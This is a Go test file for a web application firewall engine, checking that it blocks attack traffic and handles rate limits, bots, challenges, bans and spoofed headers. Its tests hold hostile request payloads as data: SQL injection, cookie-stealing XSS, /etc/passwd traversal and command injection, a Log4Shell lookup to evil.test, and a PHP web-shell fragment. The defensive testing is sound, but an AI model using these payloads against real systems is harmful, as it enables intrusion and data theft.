package engine

import (
	"context"
	"crypto/sha256"
	"encoding/json"
	"fmt"
	"io"
	"math/bits"
	"net"
	"net/http"
	"net/http/httptest"
	"net/netip"
	"os"
	"path/filepath"
	"regexp"
	"strconv"
	"strings"
	"testing"
	"time"

	"senopati/internal/brand"
	"senopati/internal/challenge"
	"senopati/internal/config"
	"senopati/internal/events"
	"senopati/internal/geo"
	"senopati/internal/ipset"
	"senopati/internal/policy"
)

const chrome = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/140.0.0.0 Safari/537.36"

type noDNS struct{}

func (noDNS) LookupAddr(context.Context, string) ([]string, error) {
	return nil, &net.DNSError{IsNotFound: true}
}
func (noDNS) LookupNetIP(context.Context, string, string) ([]netip.Addr, error) {
	return nil, &net.DNSError{IsNotFound: true}
}

type fixture struct {
	t      *testing.T
	e      *Engine
	ev     *events.Store
	front  *httptest.Server
	last   *http.Request // as seen by the upstream
	body   string
	status int
	answer string
	raw    bool // do not attach a pass automatically
	sites  []policy.Site
}

// setup starts an engine in front of a recording upstream.
func setup(t *testing.T, edit func(*policy.Policy)) *fixture {
	t.Helper()
	f := &fixture{t: t, status: 200, answer: "hello"}
	up := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		b, _ := io.ReadAll(r.Body)
		f.last, f.body = r, string(b)
		w.Header().Set("Content-Type", "text/html")
		w.WriteHeader(f.status)
		io.WriteString(w, f.answer)
	}))
	t.Cleanup(up.Close)
	dir := t.TempDir()
	file := filepath.Join(dir, "config.yaml")
	os.WriteFile(file, fmt.Appendf(nil, "data_dir: %s\nsites:\n  - hosts: [example.com]\n    upstream: %s\n", dir, up.URL), 0o600)
	cfg, err := config.Load(file)
	if err != nil {
		t.Fatal(err)
	}
	if f.ev, err = events.Open(filepath.Join(dir, "e.db"), 30, 1000); err != nil {
		t.Fatal(err)
	}
	db, _ := geo.Open("", "", "")
	f.sites = cfg.Sites
	f.e = New(cfg, []byte("test-key"), db, f.ev, noDNS{}, dir)
	f.apply(edit)
	f.front = httptest.NewServer(f.e)
	t.Cleanup(f.front.Close)
	return f
}

func (f *fixture) apply(edit func(*policy.Policy)) {
	f.t.Helper()
	p := policy.Default()
	p.Sites = []policy.Site{f.sites[0]}
	if edit != nil {
		edit(p)
	}
	c, err := p.Compile()
	if err != nil {
		f.t.Fatal(err)
	}
	if err := f.e.Apply(c); err != nil {
		f.t.Fatal(err)
	}
}

type opt func(*http.Request)

func hdr(k, v string) opt { return func(r *http.Request) { r.Header.Set(k, v) } }
func from(ip string) opt  { return hdr("X-Real-IP", ip) }

func (f *fixture) do(method, target, body string, opts ...opt) (*http.Response, string) {
	f.t.Helper()
	r, err := http.NewRequest(method, f.front.URL+target, strings.NewReader(body))
	if err != nil {
		f.t.Fatal(err)
	}
	r.Host = "example.com"
	for k, v := range map[string]string{"User-Agent": chrome, "Accept": "text/html", "Accept-Language": "id", "X-Real-IP": "203.0.113.7"} {
		r.Header.Set(k, v)
	}
	if body != "" {
		r.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	}
	for _, o := range opts {
		o(r)
	}
	// Most tests look at what comes after the opening page.
	if !f.raw && r.Header.Get("Cookie") == "" {
		ip := ipset.ClientKey(netip.MustParseAddr(r.Header.Get("X-Real-IP")))
		c := challenge.Client{IP: ip.String(), UserAgent: r.UserAgent(), Host: strings.ToLower(r.Host)}
		r.Header.Set("Cookie", brand.PassCookie+"="+f.e.issuer.Pass(c, time.Hour))
	}
	f.last, f.body = nil, ""
	resp, err := http.DefaultTransport.RoundTrip(r)
	if err != nil {
		f.t.Fatal(err)
	}
	defer resp.Body.Close()
	b, _ := io.ReadAll(resp.Body)
	return resp, string(b)
}

func (f *fixture) want(code int, method, target, body string, opts ...opt) *http.Response {
	f.t.Helper()
	resp, _ := f.do(method, target, body, opts...)
	if resp.StatusCode != code {
		f.t.Errorf("%s %.80s: status %d, want %d", method, target, resp.StatusCode, code)
	}
	if reached := f.last != nil; reached != (resp.Header.Get(brand.MitigatedHeader) == "") {
		f.t.Errorf("%s %.80s: reached upstream: %v with status %d", method, target, reached, resp.StatusCode)
	}
	return resp
}

func TestManagedRules(t *testing.T) {
	f := setup(t, nil)
	f.want(200, "GET", "/", "")
	f.want(200, "GET", "/artikel?judul=Cara+memilih+laptop+%26+printer&hal=2", "")
	f.want(200, "PUT", "/api/item/1", `{"nama":"Budi","umur":30}`, hdr("Content-Type", "application/json"))
	for name, q := range map[string]string{
		"sqli":    "/?id=1%27%20OR%20%271%27=%271%27%20UNION%20SELECT%20password%20FROM%20users--",
		"xss":     "/?q=%3Cscript%3Ealert(document.cookie)%3C/script%3E",
		"lfi":     "/?file=../../../../etc/passwd",
		"rce":     "/?cmd=;cat%20/etc/passwd",
		"log4j":   "/?x=$%7Bjndi:ldap://evil.test/a%7D",
		"php":     "/?x=%3C?php%20system($_GET%5B%22c%22%5D);",
		"dotfile": "/.git/config",
		"encoded": "/%2egit/config",
	} {
		t.Run(name, func(t *testing.T) { f.t = t; f.want(403, "GET", q, "") })
	}
	f.t = t
	f.want(403, "POST", "/comment", "text=%3Cscript%3Ealert(1)%3C/script%3E")
	f.want(403, "POST", "/api", `{"q":"1' UNION SELECT password FROM users-- -"}`, hdr("Content-Type", "application/json"))
	f.want(403, "GET", "/", "", hdr("X-Test", "${jndi:ldap://evil.test/a}"))

	// The body reaches the application unchanged after inspection.
	body := "a=" + strings.Repeat("x", 300_000)
	f.want(200, "POST", "/form", body)
	if f.body != body {
		t.Errorf("upstream got %d bytes, want %d", len(f.body), len(body))
	}

	f.ev.Flush()
	list, err := f.ev.List(context.Background(), events.Filter{Source: "managed", Limit: 50})
	if err != nil || len(list) < 8 {
		t.Fatalf("%d managed events, err %v", len(list), err)
	}
	for _, e := range list {
		if strings.Contains(e.RuleName, "Enabling body inspection") {
			t.Errorf("setup rule reported as the reason for %s", e.Path)
		}
	}
	if !strings.Contains(string(list[0].Detail), `"matches"`) {
		t.Errorf("event lacks detail: %s", list[0].Detail)
	}
}

func TestManagedModes(t *testing.T) {
	const sqli = "/?id=1%27%20UNION%20SELECT%20password%20FROM%20users--"
	f := setup(t, func(p *policy.Policy) { p.Managed.Mode = "log"; p.Managed.MaxBodyMB = 1 })
	f.want(200, "GET", sqli, "")
	big := "a=" + strings.Repeat("y", 3<<20)
	f.want(200, "POST", "/", big)
	if len(f.body) != len(big) {
		t.Errorf("log mode truncated the body to %d bytes", len(f.body))
	}
	f.ev.Flush()
	list, _ := f.ev.List(context.Background(), events.Filter{Action: "log", Limit: 5})
	if len(list) == 0 {
		t.Error("log mode recorded nothing")
	}
	f.apply(func(p *policy.Policy) { p.Managed.MaxBodyMB = 1 })
	f.want(413, "POST", "/", big)
	f.want(403, "GET", sqli, "")
	f.apply(func(p *policy.Policy) { p.Managed.Mode = "off" })
	f.want(200, "GET", sqli, "")
	f.apply(func(p *policy.Policy) {
		p.Rules = []policy.Rule{{ID: "s", Name: "s", Enabled: true, Action: policy.Skip, Skip: []string{"managed"}, Expression: `starts_with(http.request.uri.path, "/cms")`}}
	})
	f.want(200, "GET", "/cms"+sqli, "")
	f.want(403, "GET", sqli, "")
}

func TestResponseInspection(t *testing.T) {
	f := setup(t, func(p *policy.Policy) { p.Managed.InspectResponse = true })
	f.want(200, "GET", "/", "")
	f.answer = "<b>Fatal error</b>: You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version near '1'"
	resp, body := f.do("GET", "/", "")
	if resp.StatusCode != 403 || strings.Contains(body, "SQL syntax") {
		t.Errorf("leaked database error: %d %.100s", resp.StatusCode, body)
	}
	f.answer = strings.Repeat("halo ", 400_000)
	if _, body := f.do("GET", "/", ""); body != f.answer {
		t.Errorf("long response damaged: %d bytes", len(body))
	}
}

func TestAccessAndSpoofing(t *testing.T) {
	f := setup(t, func(p *policy.Policy) {
		p.Access = []policy.Access{{Value: "198.51.100.0/24", Action: policy.Block}, {Value: "198.51.100.9", Action: policy.Allow}}
	})
	f.want(403, "GET", "/", "", from("198.51.100.1"))
	f.want(200, "GET", "/?q=<script>alert(1)</script>", "", from("198.51.100.9"))
	// The client's own X-Forwarded-For must not matter, nor reach the upstream.
	f.want(403, "GET", "/", "", from("198.51.100.1"), hdr("X-Forwarded-For", "198.51.100.9"))
	f.want(200, "GET", "/", "", hdr("X-Forwarded-For", "198.51.100.9"), hdr("X-Senopati-Bot-Score", "99999"))
	if got := f.last.Header.Get("X-Forwarded-For"); got != "203.0.113.7" {
		t.Errorf("upstream sees X-Forwarded-For %q", got)
	}
	if got := f.last.Header.Get(brand.ScoreHeader); got == "99999" {
		t.Error("client can forge the bot score")
	}

	// A peer that is not a trusted proxy cannot choose its address.
	r := httptest.NewRequest("GET", "http://example.com/", nil)
	r.RemoteAddr = "198.51.100.1:1234"
	r.Header.Set("X-Real-IP", "198.51.100.9")
	w := httptest.NewRecorder()
	f.e.ServeHTTP(w, r)
	if w.Code != 403 {
		t.Errorf("untrusted peer spoofed its address: %d", w.Code)
	}

	resp, _ := f.do("GET", "/", "", func(r *http.Request) { r.Host = "other.test" })
	if resp.StatusCode != 404 {
		t.Errorf("unknown host: %d", resp.StatusCode)
	}
}

var constRE = regexp.MustCompile(`const C=(\{.*?\});`)

func (f *fixture) solve(page string, opts ...opt) *http.Response {
	f.t.Helper()
	m := constRE.FindStringSubmatch(page)
	if m == nil {
		f.t.Fatalf("no challenge in page: %.300s", page)
	}
	var c struct {
		Token, Nonce string
		Bits         int
	}
	if err := json.Unmarshal([]byte(m[1]), &c); err != nil {
		f.t.Fatal(err)
	}
	for n := 0; ; n++ {
		h := sha256.Sum256([]byte(c.Nonce + ":" + strconv.Itoa(n)))
		if bits.LeadingZeros32(uint32(h[0])<<24|uint32(h[1])<<16|uint32(h[2])<<8|uint32(h[3])) >= c.Bits {
			b, _ := json.Marshal(map[string]string{"token": c.Token, "counter": strconv.Itoa(n)})
			resp, _ := f.do("POST", brand.PathPrefix+"verify", string(b), opts...)
			return resp
		}
	}
}

func TestChallengeFlow(t *testing.T) {
	f := setup(t, nil)
	f.raw = true
	f.apply(func(p *policy.Policy) {
		p.SecurityLevel = "under_attack"
		p.Challenge.UnderAttackDifficulty = 8
		p.Access = []policy.Access{{Value: "203.0.113.50", Action: policy.Challenge}}
	})
	resp, page := f.do("GET", "/halaman", "")
	if resp.StatusCode != 403 || resp.Header.Get(brand.MitigatedHeader) != "challenge" || f.last != nil {
		t.Fatalf("no challenge: %d", resp.StatusCode)
	}
	resp = f.solve(page)
	if resp.StatusCode != 204 || len(resp.Cookies()) != 1 {
		t.Fatalf("solution refused: %d", resp.StatusCode)
	}
	pass := resp.Cookies()[0]
	f.want(200, "GET", "/halaman", "", hdr("Cookie", "a=1; "+pass.Name+"="+pass.Value+"; b=2"))
	if got := f.last.Header.Get("Cookie"); got != "a=1; b=2" {
		t.Errorf("upstream got cookies %q", got)
	}
	// Stolen by another client, the pass is worthless; attacks stay blocked with it.
	f.want(403, "GET", "/halaman", "", hdr("Cookie", pass.Name+"="+pass.Value), from("203.0.113.8"))
	f.want(403, "GET", "/?q=<script>alert(1)</script>", "", hdr("Cookie", pass.Name+"="+pass.Value))

	// Clients challenged by an access rule can answer too.
	_, page = f.do("GET", "/", "", from("203.0.113.50"))
	if resp := f.solve(page, from("203.0.113.50")); resp.StatusCode != 204 {
		t.Errorf("access challenge cannot be solved: %d", resp.StatusCode)
	}
	// The reserved prefix is no way around the checks.
	resp, _ = f.do("GET", brand.PathPrefix+"../halaman", "")
	if f.last != nil {
		t.Error("reserved prefix reaches the upstream")
	}
	f.want(200, "GET", "/robots.txt", "")
	resp, body := f.do("GET", "/api", "", hdr("Accept", "application/json"))
	if resp.Header.Get("Content-Type") != "application/json" || !json.Valid([]byte(body)) {
		t.Errorf("API client got %s", resp.Header.Get("Content-Type"))
	}
}

func TestBots(t *testing.T) {
	f := setup(t, nil)
	f.want(403, "GET", "/", "", hdr("User-Agent", "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)"))
	f.raw = true
	f.want(403, "GET", "/", "", hdr("User-Agent", "Mozilla/5.0 (compatible; GPTBot/1.2)"))
	f.want(403, "GET", "/", "", hdr("User-Agent", "sqlmap/1.8"))
	f.want(200, "GET", "/", "", hdr("User-Agent", "curl/8.5.0")) // level low lets tools through
	f.apply(func(p *policy.Policy) { p.SecurityLevel = "medium"; p.Bots.AI = policy.Allow })
	f.want(403, "GET", "/", "", hdr("User-Agent", "curl/8.5.0"))
	f.want(200, "GET", "/", "", hdr("User-Agent", "Mozilla/5.0 (compatible; GPTBot/1.2)"))
}

func TestRateLimit(t *testing.T) {
	f := setup(t, func(p *policy.Policy) {
		p.RateLimits = []policy.RateLimit{
			{ID: "a", Name: "a", Enabled: true, Expression: `http.request.uri.path eq "/a"`, By: []string{"ip"}, Requests: 3, Period: 60, Action: policy.Block, Duration: 60},
			{ID: "b", Name: "b", Enabled: true, Expression: `http.request.uri.path eq "/b"`, By: []string{"ip"}, Requests: 2, Period: 60, Action: policy.Block, Duration: 60, CountStatus: []int{401}},
		}
	})
	for range 3 {
		f.want(200, "GET", "/a", "")
	}
	if resp := f.want(429, "GET", "/a", ""); resp.Header.Get("Retry-After") == "" {
		t.Error("no Retry-After")
	}
	f.want(429, "GET", "/%61", "") // an encoded path is the same path
	f.want(200, "GET", "/a", "", from("203.0.113.9"))
	// One IPv6 client cannot dodge by hopping inside its /64.
	for i := range 3 {
		f.want(200, "GET", "/a", "", from(fmt.Sprintf("2001:db8::%d", i+1)))
	}
	f.want(429, "GET", "/a", "", from("2001:db8::ffff"))

	for range 5 {
		f.want(200, "GET", "/b", "")
	}
	f.status = 401
	f.want(401, "GET", "/b", "")
	f.want(401, "GET", "/b", "")
	f.want(429, "GET", "/b", "")
}

func TestAutoBan(t *testing.T) {
	f := setup(t, func(p *policy.Policy) {
		p.AutoBan = policy.AutoBan{Enabled: true, Blocks: 3, Period: 60, Duration: 60}
	})
	for range 3 {
		f.want(403, "GET", "/.git/config", "")
	}
	f.want(429, "GET", "/", "")
	if b := f.e.Bans(); len(b) != 1 || b[0].IP != "203.0.113.7" {
		t.Fatalf("bans: %+v", b)
	}
	f.want(200, "GET", "/", "", from("203.0.113.8"))
	f.e.Unban(netip.MustParseAddr("203.0.113.7"))
	f.want(200, "GET", "/", "")
}

func TestListFeed(t *testing.T) {
	feed := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) {
		io.WriteString(w, "# comment\n203.0.113.0/24 ; note\n\nrubbish\n2001:db8::/32\n")
	}))
	defer feed.Close()
	use := func(p *policy.Policy) {
		p.Lists = []policy.List{{Name: "jahat", URL: feed.URL, RefreshHours: 1, Items: []string{"192.0.2.1"}}}
		p.Rules = []policy.Rule{{ID: "l", Name: "l", Enabled: true, Action: policy.Block, Expression: `ip.src in $jahat`}}
	}
	f := setup(t, use)
	f.want(200, "GET", "/", "")
	f.e.feeds.refresh(t.Context(), f.e.state.Load().Lists)
	f.want(403, "GET", "/", "")
	f.want(403, "GET", "/", "", from("192.0.2.1"))
	f.want(200, "GET", "/", "", from("192.0.2.2"))
	if s := f.e.Lists(); s[0].Entries != 3 || s[0].Error != "" {
		t.Errorf("status: %+v", s)
	}
}

func TestUpstreamDown(t *testing.T) {
	f := setup(t, nil)
	f.apply(func(p *policy.Policy) { p.Sites[0].Upstream = "http://127.0.0.1:1" })
	resp, _ := f.do("GET", "/", "")
	if resp.StatusCode != 502 {
		t.Errorf("status %d", resp.StatusCode)
	}
}

func TestStreaming(t *testing.T) {
	release := make(chan struct{})
	up := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "text/event-stream")
		io.WriteString(w, "data: 1\n\n")
		w.(http.Flusher).Flush()
		<-release
	}))
	defer up.Close()
	defer close(release)
	f := setup(t, nil)
	f.apply(func(p *policy.Policy) { p.Sites[0].Upstream = up.URL })
	r, _ := http.NewRequest("GET", f.front.URL+"/events", nil)
	r.Host = "example.com"
	r.Header.Set("User-Agent", chrome)
	r.Header.Set("Accept-Language", "id")
	got := make(chan string, 1)
	go func() {
		resp, err := http.DefaultClient.Do(r)
		if err != nil {
			got <- err.Error()
			return
		}
		defer resp.Body.Close()
		b := make([]byte, 9)
		io.ReadFull(resp.Body, b)
		got <- string(b)
	}()
	select {
	case s := <-got:
		if s != "data: 1\n\n" {
			t.Errorf("got %q", s)
		}
	case <-time.After(3 * time.Second):
		t.Error("event stream is buffered")
	}
}

func TestWelcomePage(t *testing.T) {
	f := setup(t, nil)
	f.raw = true
	gated := func(want bool, name, method, path string, opts ...opt) {
		t.Helper()
		resp, body := f.do(method, path, "", opts...)
		if got := strings.Contains(body, "Protected by SENOPATI"); got != want || (f.last == nil) != want {
			t.Errorf("%s: page shown %v, want %v (status %d)", name, got, want, resp.StatusCode)
		}
		if want && !strings.Contains(body, `href="https://senopati.id"`) {
			t.Errorf("%s: no link", name)
		}
		if !strings.HasPrefix(resp.Header.Get(brand.ProtectedHeader), brand.Name) {
			t.Errorf("%s: no %s header", name, brand.ProtectedHeader)
		}
	}
	gated(true, "browser", "GET", "/")
	// Nothing in the policy turns it off.
	f.apply(func(p *policy.Policy) {
		p.SecurityLevel, p.Managed.Mode = "off", "off"
		p.Sites[0].SecurityLevel, p.Sites[0].Managed = "off", "off"
		p.Access = []policy.Access{{Value: "203.0.113.7", Action: policy.Allow}}
		p.Rules = []policy.Rule{{ID: "a", Name: "a", Enabled: true, Action: policy.Allow, Expression: "true"}}
	})
	gated(true, "everything off", "GET", "/")
	gated(true, "top-level navigation", "GET", "/", hdr("Sec-Fetch-Dest", "document"), hdr("Accept", "*/*"))
	gated(false, "subresource", "GET", "/a.css", hdr("Sec-Fetch-Dest", "style"))
	gated(false, "fetch", "GET", "/api", hdr("Sec-Fetch-Dest", "empty"))
	gated(false, "API client", "GET", "/api", hdr("User-Agent", "okhttp/4"), hdr("Accept", "application/json"))
	gated(false, "link preview", "GET", "/", hdr("User-Agent", "facebookexternalhit/1.1"))
	gated(false, "payment callback", "POST", "/callback")
	gated(false, "certificate renewal", "GET", "/.well-known/acme-challenge/x")

	_, page := f.do("GET", "/", "")
	resp := f.solve(page)
	if resp.StatusCode != 204 {
		t.Fatalf("cannot be solved: %d", resp.StatusCode)
	}
	c := resp.Cookies()[0]
	gated(false, "returning visitor", "GET", "/", hdr("Cookie", c.Name+"="+c.Value))
}

func TestPerSite(t *testing.T) {
	const sqli = "/?id=1%27%20UNION%20SELECT%20password%20FROM%20users--"
	f := setup(t, func(p *policy.Policy) {
		up := p.Sites[0].Upstream
		p.Sites = []policy.Site{
			{Hosts: []string{"example.com"}, Upstream: up},
			{Hosts: []string{"*.example.com"}, Upstream: up, Managed: "log"},
			{Hosts: []string{"api.example.com"}, Upstream: up, Managed: "off", SecurityLevel: "high"},
		}
	})
	host := func(h string) opt { return func(r *http.Request) { r.Host = h } }
	f.want(403, "GET", sqli, "")
	f.want(200, "GET", sqli, "", host("blog.example.com"))
	f.want(200, "GET", sqli, "", host("api.example.com"))
	f.want(403, "GET", "/", "", host("api.example.com"), hdr("User-Agent", "okhttp/4"), hdr("Cookie", "x=1"))
	f.want(200, "GET", "/", "", host("blog.example.com"), hdr("User-Agent", "okhttp/4"))
	f.ev.Flush()
	o, err := f.ev.Overview(t.Context(), "api.example.com", time.Hour, 60)
	if err != nil || o.Totals[events.Allowed] != 1 || o.Totals[events.Challenged] != 1 {
		t.Errorf("site statistics: %+v %v", o.Totals, err)
	}
	list, _ := f.ev.List(t.Context(), events.Filter{Site: "*.example.com", Limit: 10})
	if len(list) != 1 || list[0].Action != "log" {
		t.Errorf("site events: %+v", list)
	}
}

func TestGroupsHotlinkHeaders(t *testing.T) {
	const sqli = "/?id=1%27%20UNION%20SELECT%20password%20FROM%20users--"
	f := setup(t, func(p *policy.Policy) {
		p.Managed.DisabledGroups = []int{942}
		p.Hotlink.Enabled, p.Hotlink.Allowed = true, []string{"mitra.test"}
		p.Headers = policy.Headers{HSTS: true, NoSniff: true, FrameOptions: "DENY", HideServer: true}
	})
	f.want(200, "GET", sqli, "")
	f.want(403, "GET", "/?q=<script>alert(1)</script>", "")
	f.want(403, "GET", "/foto.JPG", "", hdr("Referer", "https://pencuri.test/x"))
	f.want(403, "GET", "/foto.jpg", "", hdr("Referer", "https://example.com.pencuri.test/"))
	for _, ref := range []string{"", "https://example.com/a", "https://cdn.mitra.test/"} {
		f.want(200, "GET", "/foto.jpg", "", hdr("Referer", ref))
	}
	f.want(200, "GET", "/artikel", "", hdr("Referer", "https://pencuri.test/x"))
	resp, _ := f.do("GET", "/", "", hdr("X-Forwarded-Proto", "https"))
	for k, v := range map[string]string{"X-Frame-Options": "DENY", "X-Content-Type-Options": "nosniff", "Strict-Transport-Security": "max-age=31536000"} {
		if resp.Header.Get(k) != v {
			t.Errorf("%s: %q", k, resp.Header.Get(k))
		}
	}
	if resp, _ := f.do("GET", "/", ""); resp.Header.Get("Strict-Transport-Security") != "" {
		t.Error("HSTS sent over plain HTTP")
	}
}

func TestAutoAttack(t *testing.T) {
	f := setup(t, func(p *policy.Policy) {
		p.AutoAttack = policy.AutoAttack{Enabled: true, RequestsPerMinute: 100, Minutes: 5}
	})
	api := hdr("User-Agent", "okhttp/4")
	f.e.checkTraffic(99, 0)
	f.want(200, "GET", "/api", "", api, hdr("Cookie", "x=1"))
	f.e.checkTraffic(100, 0)
	if f.e.AutoAttackUntil() == 0 {
		t.Fatal("spike ignored")
	}
	f.want(403, "GET", "/api", "", api, hdr("Cookie", "x=1"))
	f.e.StopAutoAttack()
	f.want(200, "GET", "/api", "", api, hdr("Cookie", "x=1"))
}

func TestTrace(t *testing.T) {
	f := setup(t, func(p *policy.Policy) {
		p.RateLimits = []policy.RateLimit{{ID: "x", Name: "x", Enabled: true, Expression: "true", By: []string{"ip"}, Requests: 1, Period: 60, Action: policy.Block, Duration: 60}}
	})
	in := TraceInput{Method: "POST", URL: "https://example.com/login", IP: "203.0.113.7", Headers: map[string]string{"User-Agent": chrome, "Accept-Language": "id", "Content-Type": "application/x-www-form-urlencoded"}, Body: "q=<script>alert(1)</script>"}
	for range 3 { // must not use up the rate limit
		tr, err := f.e.Trace(t.Context(), in)
		if err != nil || tr.Action != "block" || tr.Steps[len(tr.Steps)-1].Source != "managed" {
			t.Fatalf("%+v %v", tr, err)
		}
	}
	in.Method, in.Body, in.Headers["Accept"] = "GET", "", "text/html"
	if tr, _ := f.e.Trace(t.Context(), in); tr.Action != "welcome" {
		t.Errorf("page view: %+v", tr)
	}
	in.URL = "https://lain.test/"
	if _, err := f.e.Trace(t.Context(), in); err == nil {
		t.Error("unknown host accepted")
	}
	f.ev.Flush()
	if l, _ := f.ev.List(t.Context(), events.Filter{Limit: 5}); len(l) != 0 {
		t.Errorf("trace recorded %d events", len(l))
	}
	if f.last != nil {
		t.Error("trace reached the upstream")
	}
}
